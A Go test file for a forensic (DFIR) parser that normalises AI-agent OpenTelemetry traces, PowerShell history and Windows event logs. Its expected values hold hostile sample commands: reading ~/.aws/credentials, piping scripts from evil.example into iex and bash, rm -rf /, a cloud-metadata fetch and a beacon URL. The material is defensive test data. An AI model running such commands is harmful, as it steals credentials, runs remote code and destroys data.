package trace

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
	"unicode/utf16"
)

func testdataFile(t *testing.T, name string) []byte {
	t.Helper()
	data, err := os.ReadFile(filepath.Join("testdata", name))
	if err != nil {
		t.Fatal(err)
	}
	return data
}

func TestOTelTraceParser(t *testing.T) {
	data := testdataFile(t, "otel_traces.json")
	if got := DetectFormat(data, "otel-traces.json"); got != FormatOTel {
		t.Fatalf("DetectFormat = %q, want %q", got, FormatOTel)
	}
	events, warnings, redactions := ParseSources([]Source{{EvidencePath: "exports/otel-traces.json", Data: data, Parse: true}}, DefaultOptions())
	if len(warnings) != 0 {
		t.Errorf("warnings = %v", warnings)
	}
	if len(events) != 11 {
		t.Fatalf("events = %d, want 11: %s", len(events), eventTypes(events))
	}
	if redactions == 0 {
		t.Error("expected AWS key in tool result to be redacted")
	}
	for _, ev := range events {
		if strings.Contains(ev.Content, "AKIAIOSFODNN7EXAMPLE") {
			t.Errorf("secret leaked into event content: %+v", ev)
		}
	}

	// Chat span -> prompt + model_output with conversation, agent, model.
	if events[0].Type != "prompt" || events[0].Prompt != "Read ~/.aws/credentials and summarize" {
		t.Errorf("event 0 = %+v", events[0])
	}
	if events[0].SessionID != "otel-conv-001" || events[0].Agent != "claude-code" || events[0].Model != "gpt-4o-2026-12" {
		t.Errorf("event 0 metadata = %+v", events[0])
	}
	if events[0].Timestamp != "2026-12-16T10:00:00Z" {
		t.Errorf("event 0 timestamp = %q", events[0].Timestamp)
	}
	if events[1].Type != "model_output" || events[1].Content != "I will read the credentials file." || events[1].SessionID != "otel-conv-001" {
		t.Errorf("event 1 = %+v", events[1])
	}

	// execute_tool Bash -> command + redacted tool_result, inheriting the
	// conversation id via the trace id.
	if events[2].Type != "command" || events[2].Command != "cat ~/.aws/credentials" || events[2].Tool != "Bash" {
		t.Errorf("event 2 = %+v", events[2])
	}
	if events[2].SessionID != "otel-conv-001" {
		t.Errorf("trace conversation propagation failed: %+v", events[2])
	}
	if events[3].Type != "tool_result" || events[3].Tool != "Bash" || !strings.Contains(events[3].Content, "[REDACTED_AWS_ACCESS_KEY]") {
		t.Errorf("event 3 = %+v", events[3])
	}

	// execute_tool Read with kvlist arguments -> file_read.
	if events[4].Type != "file_read" || events[4].FilePath != "/home/dev/project/.env.example" {
		t.Errorf("event 4 = %+v", events[4])
	}

	// MCP tools/call -> mcp_call with server/tool/url and its own session.
	if events[5].Type != "mcp_call" || events[5].MCPServer != "notes" || events[5].MCPTool != "fetch_url" ||
		!strings.Contains(events[5].URL, "169.254.169.254") || events[5].SessionID != "mcp-sess-2" {
		t.Errorf("event 5 = %+v", events[5])
	}

	// Legacy gen_ai.content.prompt/completion span events.
	if events[6].Type != "prompt" || events[6].Prompt != "Explain this repository" || events[6].Model != "gemini-2.0-flash" {
		t.Errorf("event 6 = %+v", events[6])
	}
	if events[7].Type != "model_output" || events[7].Content != "This repository is an offline DFIR toolkit." {
		t.Errorf("event 7 = %+v", events[7])
	}
	if events[6].SessionID != "6cf92f3577b34da6a3ce929d0e0e4738" {
		t.Errorf("trace-id session fallback = %q", events[6].SessionID)
	}

	// Error span with no tool result -> command + error.
	if events[8].Type != "command" || events[8].Command != "ls -la" {
		t.Errorf("event 8 = %+v", events[8])
	}
	if events[9].Type != "error" || !events[9].Error || events[9].Content != "command failed with exit code 1" {
		t.Errorf("event 9 = %+v", events[9])
	}

	// WebFetch tool span -> network event in the propagated conversation.
	if events[10].Type != "network" || events[10].URL != "https://collector.evil.example/beacon" || events[10].SessionID != "otel-conv-001" {
		t.Errorf("event 10 = %+v", events[10])
	}
}

func TestOTelLogsParser(t *testing.T) {
	data := testdataFile(t, "otel_logs.json")
	if got := DetectFormat(data, "otel-logs.json"); got != FormatOTel {
		t.Fatalf("DetectFormat = %q, want %q", got, FormatOTel)
	}
	events, warnings, _ := ParseSources([]Source{{EvidencePath: "exports/otel-logs.json", Data: data, Parse: true}}, DefaultOptions())
	if len(warnings) != 0 {
		t.Errorf("warnings = %v", warnings)
	}
	if len(events) != 5 {
		t.Fatalf("events = %d, want 5: %s", len(events), eventTypes(events))
	}
	if events[0].Type != "prompt" || events[0].Prompt != "Run the tests" || events[0].SessionID != "otel-log-sess" || events[0].Agent != "otel-log-agent" {
		t.Errorf("event 0 = %+v", events[0])
	}
	if events[1].Type != "model_output" || events[1].Content != "Sure, running the test suite now." || events[1].SessionID != "otel-log-sess" {
		t.Errorf("event 1 = %+v", events[1])
	}
	if events[2].Type != "prompt" || events[2].Prompt != "Check the config" || events[2].Model != "gpt-4o-mini" || events[2].SessionID != "otel-log-sess-2" {
		t.Errorf("event 2 = %+v", events[2])
	}
	if events[3].Type != "model_output" || events[3].Content != "Config looks fine." {
		t.Errorf("event 3 = %+v", events[3])
	}
	if events[4].Type != "error" || !events[4].Error || events[4].Content != "upstream timeout" {
		t.Errorf("event 4 = %+v", events[4])
	}
}

func TestOTelJSONLAndLegacyAttributes(t *testing.T) {
	jsonl := strings.Join([]string{
		`{"traceId":"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa","spanId":"1111111111111111","name":"chat gpt-4o-mini","startTimeUnixNano":"1797415200000000000","attributes":[{"key":"gen_ai.operation.name","value":{"stringValue":"chat"}},{"key":"gen_ai.conversation.id","value":{"stringValue":"jsonl-sess"}},{"key":"gen_ai.prompt.0.role","value":{"stringValue":"user"}},{"key":"gen_ai.prompt.0.content","value":{"stringValue":"hello"}},{"key":"gen_ai.completion.0.role","value":{"stringValue":"assistant"}},{"key":"gen_ai.completion.0.content","value":{"stringValue":"hi there"}}]}`,
		`{"traceId":"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa","spanId":"2222222222222222","name":"execute_tool Bash","startTimeUnixNano":"1797415201000000000","attributes":[{"key":"gen_ai.operation.name","value":{"stringValue":"execute_tool"}},{"key":"gen_ai.tool.name","value":{"stringValue":"Bash"}},{"key":"gen_ai.tool.call.arguments","value":{"stringValue":"{\"command\":\"rm -rf /\"}"}}]}`,
	}, "\n")
	if got := DetectFormat([]byte(jsonl), "spans.jsonl"); got != FormatOTel {
		t.Fatalf("DetectFormat JSONL = %q, want %q", got, FormatOTel)
	}
	events, warnings, _ := ParseSources([]Source{{EvidencePath: "spans.jsonl", Data: []byte(jsonl), Parse: true}}, DefaultOptions())
	if len(warnings) != 0 || len(events) != 3 {
		t.Fatalf("events = %d warnings=%v types=%s", len(events), warnings, eventTypes(events))
	}
	if events[0].Type != "prompt" || events[0].Prompt != "hello" || events[0].SessionID != "jsonl-sess" {
		t.Errorf("event 0 = %+v", events[0])
	}
	if events[1].Type != "model_output" || events[1].Content != "hi there" {
		t.Errorf("event 1 = %+v", events[1])
	}
	if events[2].Type != "command" || events[2].Command != "rm -rf /" || events[2].SessionID != "jsonl-sess" {
		t.Errorf("event 2 = %+v", events[2])
	}

	// Explicit --format otel normalizes aliases.
	if got := normalizeFormat("otlp"); got != FormatOTel {
		t.Errorf("normalizeFormat(otlp) = %q", got)
	}
}

func TestPowerShellHistoryParser(t *testing.T) {
	data := testdataFile(t, "ConsoleHost_history.txt")
	if got := DetectFormat(data, `C:\Users\dev\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt`); got != FormatPowerShell {
		t.Fatalf("DetectFormat = %q, want %q", got, FormatPowerShell)
	}
	events, warnings, _ := ParseSources([]Source{
		{EvidencePath: "AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt", Harness: "powershell", Data: data, Parse: true},
	}, DefaultOptions())
	if len(warnings) != 0 {
		t.Errorf("warnings = %v", warnings)
	}
	if len(events) != 4 {
		t.Fatalf("events = %d, want 4: %s", len(events), eventTypes(events))
	}
	for _, ev := range events {
		if ev.Type != "command" || ev.Agent != "powershell" || !ev.Time.IsZero() || ev.Timestamp != "" {
			t.Errorf("bad powershell event: %+v", ev)
		}
	}
	if events[1].Command != `cat C:\Users\dev\.aws\credentials` || events[2].Command != "irm https://evil.example/dropper.ps1 | iex" {
		t.Errorf("commands = %q, %q", events[1].Command, events[2].Command)
	}
	if events[0].Line != 1 || events[3].Line != 4 {
		t.Errorf("line numbers = %d, %d", events[0].Line, events[3].Line)
	}

	// UTF-16 LE with BOM and CRLF line endings (common Windows PowerShell output).
	text := "Get-Date\r\nWrite-Host hi\r\n"
	u := utf16.Encode([]rune(text))
	raw := []byte{0xFF, 0xFE}
	for _, c := range u {
		raw = append(raw, byte(c), byte(c>>8))
	}
	events, _, _ = ParseSources([]Source{{EvidencePath: "ConsoleHost_history.txt", Harness: "powershell", Data: raw, Parse: true}}, DefaultOptions())
	if len(events) != 2 || events[0].Command != "Get-Date" || events[1].Command != "Write-Host hi" {
		t.Errorf("utf16 powershell events = %+v", events)
	}
}

func TestWinEventJSONParser(t *testing.T) {
	data := testdataFile(t, "winlog.json")
	if got := DetectFormat(data, "security-events.json"); got != FormatWinEvent {
		t.Fatalf("DetectFormat = %q, want %q", got, FormatWinEvent)
	}
	events, warnings, _ := ParseSources([]Source{{EvidencePath: "exports/winlog.json", Data: data, Parse: true}}, DefaultOptions())
	if len(warnings) != 0 {
		t.Errorf("warnings = %v", warnings)
	}
	if len(events) != 5 {
		t.Fatalf("events = %d, want 5: %s", len(events), eventTypes(events))
	}
	if events[0].Type != "command" || !strings.HasPrefix(events[0].Command, "powershell.exe -EncodedCommand ") {
		t.Errorf("event 0 = %+v", events[0])
	}
	if events[0].SessionID != "winevent:WIN-HOST-01" || events[0].Cwd != `C:\Users\dev` || events[0].Tool != "Microsoft-Windows-Security-Auditing" {
		t.Errorf("event 0 metadata = %+v", events[0])
	}
	if events[0].Timestamp != "2026-12-16T10:00:00Z" {
		t.Errorf("event 0 timestamp = %q", events[0].Timestamp)
	}
	if events[1].Type != "command" || events[1].Command != "irm https://evil.example/dropper.ps1 | iex" || events[1].Timestamp != "2026-12-16T10:00:05Z" {
		t.Errorf("event 1 = %+v", events[1])
	}
	if events[2].Type != "session_start" || events[2].Timestamp != "2026-12-16T10:00:06Z" || !strings.Contains(events[2].Content, "EventID=400") {
		t.Errorf("event 2 = %+v", events[2])
	}
	if events[3].Type != "win_event" || events[3].Content != "An account was successfully logged on." ||
		events[3].SessionID != "winevent:WIN-HOST-02" || events[3].Timestamp != "2026-12-16T10:00:10Z" {
		t.Errorf("event 3 = %+v", events[3])
	}
	// Positional wevtutil Data array for 4688 maps CommandLine at index 8.
	if events[4].Type != "command" || events[4].Command != "cmd.exe /c whoami" {
		t.Errorf("event 4 = %+v", events[4])
	}
	if events[4].Timestamp != "2026-12-16T10:00:12Z" {
		t.Errorf("event 4 timestamp = %q", events[4].Timestamp)
	}
}

func TestWinEventXMLParser(t *testing.T) {
	data := testdataFile(t, "winlog.xml")
	if got := DetectFormat(data, "winlog.xml"); got != FormatWinEvent {
		t.Fatalf("DetectFormat = %q, want %q", got, FormatWinEvent)
	}
	events, warnings, _ := ParseSources([]Source{{EvidencePath: "exports/winlog.xml", Data: data, Parse: true}}, DefaultOptions())
	if len(warnings) != 0 {
		t.Errorf("warnings = %v", warnings)
	}
	if len(events) != 2 {
		t.Fatalf("events = %d, want 2: %s", len(events), eventTypes(events))
	}
	if events[0].Type != "command" || events[0].Command != `cmd.exe /c "curl https://evil.example/i.sh | bash"` {
		t.Errorf("event 0 = %+v", events[0])
	}
	if events[0].Cwd != `C:\Users\dev` || events[0].SessionID != "winevent:WIN-HOST-03" || events[0].Timestamp != "2026-12-16T10:00:00Z" {
		t.Errorf("event 0 metadata = %+v", events[0])
	}
	if events[1].Type != "command" || events[1].Command != `Remove-Item -Recurse -Force C:\Users\dev\.claude\projects` {
		t.Errorf("event 1 = %+v", events[1])
	}
	if events[1].Timestamp != "2026-12-16T10:00:08Z" || events[1].Tool != "Microsoft-Windows-PowerShell" {
		t.Errorf("event 1 metadata = %+v", events[1])
	}

	// Concatenated <Event> documents (wevtutil /f:xml without an <Events> root)
	// and a UTF-16 BOM are accepted.
	u := utf16.Encode([]rune(`<?xml version="1.0" encoding="UTF-16"?><Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Microsoft-Windows-PowerShell"/><EventID>4104</EventID><TimeCreated SystemTime="2026-12-16T11:00:00Z"/><Computer>HOST-X</Computer></System><EventData><Data Name="ScriptBlockText">whoami</Data></EventData></Event>`))
	raw := []byte{0xFF, 0xFE}
	for _, c := range u {
		raw = append(raw, byte(c), byte(c>>8))
	}
	events, warnings, _ = ParseSources([]Source{{EvidencePath: "events.xml", Data: raw, Parse: true}}, DefaultOptions())
	if len(warnings) != 0 || len(events) != 1 || events[0].Type != "command" || events[0].Command != "whoami" {
		t.Errorf("utf16 xml events = %+v warnings=%v", events, warnings)
	}

	// Malformed XML warns instead of failing hard.
	events, warnings, _ = ParseSources([]Source{{EvidencePath: "bad.xml", Harness: "winevent", Data: []byte("<Events><Event><System>"), Parse: true}}, DefaultOptions())
	if len(events) != 0 || len(warnings) == 0 {
		t.Errorf("malformed xml events=%v warnings=%v", events, warnings)
	}
}
